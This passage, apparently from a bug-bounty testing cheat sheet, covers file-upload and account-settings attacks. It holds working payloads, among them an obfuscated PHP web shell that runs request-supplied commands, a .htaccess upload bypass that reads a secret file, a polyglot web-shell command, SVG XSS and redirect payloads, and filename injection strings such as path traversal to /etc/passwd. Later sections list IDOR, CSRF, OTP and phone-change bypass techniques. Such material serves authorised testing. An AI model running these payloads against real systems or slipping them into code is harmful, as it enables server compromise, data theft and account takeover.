<?php $_="{"; $_=($_^"<").($_^">;").($_^"/"); ?><?=${'_'.$_}['_'](${'_'.$_}['__']);?>
# ?_=system&__=ls
```

### Content-Type / Content-Length Bypass
- Preserve filename, change `Content-Type:` to `image/jpeg`, `image/gif`, or `image/png`.
- Small malicious code for content-length checks: `<?='$_GET[x]'?>`

### Impact by Extension
```
asp, aspx, php5, php, php3 → webshell / RCE
svg                        → stored XSS, SSRF, XXE
gif                        → stored XSS, SSRF
csv                        → CSV injection
xml                        → XXE
avi                        → LFI, SSRF
html, js                   → HTML injection, XSS, open redirect
png, jpeg                  → pixel flood DoS
zip                        → RCE via LFI, DoS
pdf, pptx                  → SSRF, blind XXE
```

### Filename Tests
- [ ] Path traversal: `../../etc/passwd/logo.png`, `../../../logo.png`
- [ ] SQLi: `'sleep(10).jpg`, `sleep(10)-- -.jpg`
- [ ] Command injection: `; sleep 10;`
- [ ] XSS: `<svg onload=alert(document.domain)>.svg`

### ImageTragick
- SVG = XML data; ImageMagick processing library is vulnerable to SSRF and RCE. (4lemon.ru Facebook ImageTragick RCE.)

### Web Shell via Blacklist Bypass (.htaccess)
Upload `.htaccess` mapping a custom extension to PHP, then upload the payload with that extension:
```http
Content-Disposition: form-data; name="avatar"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .l33t
---
Content-Disposition: form-data; name="avatar"; filename="exploit.l33t"
Content-Type: application/octet-stream

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

### Polyglot Web Shell (PortSwigger lab)
```
exiftool.exe -Comment="<?php echo 'START ' . 'Hacked By h0tak88r :)' . ' END'; ?>" download.png -o polyglot.php
```

### EXIF Data Not Stripped
- Upload images (use github.com/ianare/exif-samples), find the uploaded path, check EXIF at `exif.regex.info/exif.cgi`. Geolocation/metadata not stripped = report (HackerOne #906907 — IDOR + geolocation leak).

### SVG Exploitations
SVG → XSS:
```xml
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">
<rect width="300" height="100" style="fill:rgb(0,0,255);stroke-width:3;stroke:rgb(0,0,0)" />
<script type="text/javascript">alert("h0tak88r XSS");</script>
</svg>
```
SVG → Open Redirect:
```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<svg onload="window.location='http://www.google.com'" xmlns="http://www.w3.org/2000/svg"></svg>
```

### Notable HackerOne Upload Reports
- RCE on semrush.com logo upload (#403417); Webshell on ecjobs.starbucks.com.cn (#506646); Blind XSS on image upload, CS Money $1000 (#1010466); Unrestricted upload ambassador.mail.ru $3000 (#854032); SSRF leaking GCP data/SSH keys via upload, Vimeo (#549882); External SSRF + local file read via FFmpeg HLS video upload, TikTok $2727 (#1062888); XXE via SVG upload → SSRF, Zivver (#897244); Avatar upload arbitrary file overwrite, Mail.ru $750 (#671605); SSRF in VCARD photo upload, Open-Xchange $850 (#296045).

## Change Name Feature

### Path Overwrite
- `test.com/user/tester` → try overwriting reserved paths → `test.com/user/login.php`.

### Injection Bugs
- XSS via account name (stored).
- ATO PII chained with stored XSS.
- **Self-XSS → Open Redirect**: register with unverified email, set name to a `meta refresh` payload pointing to an external site, then log in via Google. Accessing settings redirects users elsewhere (can block legitimate registration).

### BOPLA (Broken Object Property Level Authorization)
- Add an `email` parameter to a **name-change** request → change any account's email to an arbitrary address without authentication → account lockout / permanent denial of access for the legitimate user.

## Change Phone Numbers

### Direct API Reuse (GraphQL/REST bypass)
- Replay onboarding/signup requests (`SetPhoneNumber`, `VerifyPhoneNumber`, `/api/v1/register/phone`) from an active, fully-established session with a new number.
- **HTTP verb swap**: if signup used `POST`, try `PUT`/`PATCH` on the profile endpoint with the same param names.
- **Keep conditional params**: retain `"is_signup": true` or `"step": 3` to trick the backend into thinking you're still onboarding.

### Parameter Pollution
- Inject `mobile`, `phone`, `telephone`, `contact_number` into general profile-update requests (`POST /api/v1/user/update`) even if the UI only edits name/bio.
- Array/JSON wrapping or classic pollution:
```http
POST /api/user/settings

email=user@test.com&phone=+1234567890
```

### GraphQL Field Injection
- Add the phone mutation field into a standard profile-update mutation, e.g. `phoneNumber: "+1234567890"` inside `updateProfile`.

### Verification & State Flaws
- **Cross-account OTP**: trigger `VerifyPhoneNumber` from Account A, submit the OTP using Account B's session/token.
- **Force state rollback**: unlink a third-party login (Apple/Google) to push the app into a re-verify / change-phone state.
- **Race conditions**: send simultaneous update/verify requests to bypass rate limits or state checks.

### Check for OLD Mutations
- Grab the introspection schema. Deprecated `SetPhoneNumber` may coexist with an older `AddMobileNumber` that lacks state restrictions entirely.

### Replay Attack (real case)
GraphQL onboarding had no later "change phone" button. Replaying `SetPhoneNumber` (op 1) with a new number → 200 OK + OTP sent to the new number; submitting that OTP via `VerifyPhoneNumber` (op 2) → phone changed despite the feature being disabled in UI.

## Billing / Shipping Address Management
- [ ] CSRF in Create Billing Address
- [ ] IDOR in Editing Billing Address
- [ ] IDOR in Delete Billing Address
- [ ] Create address in another account's settings via IDOR in `user_id=` parameter
- [ ] Chain IDOR + CSRF to delete another user's billing address
- [ ] Chain IDOR + CSRF to edit another user's billing address

## Integrations — Webhooks
- [ ] CSRF in integration OAuth flow
- [ ] Open Redirect when Google-linking OAuth via `redirect_uri=`
- [ ] SSRF in the webhook testing feature
- [ ] CSRF to add your webhook into another user's projects
- [ ] IDOR when editing webhooks
- [ ] IDOR when deleting webhooks

## API Key Management
- [ ] CSRF to delete another user's API keys with 1-click
- [ ] IDOR in `workspaceID=` → retrieve another user's API key
- [ ] IDOR to edit another user's API key details
- [ ] Privilege escalation: Guest member can read/edit/delete org API keys
- [ ] Stale-privilege: Admin generates an API key, gets downgraded to member, but the old key still works
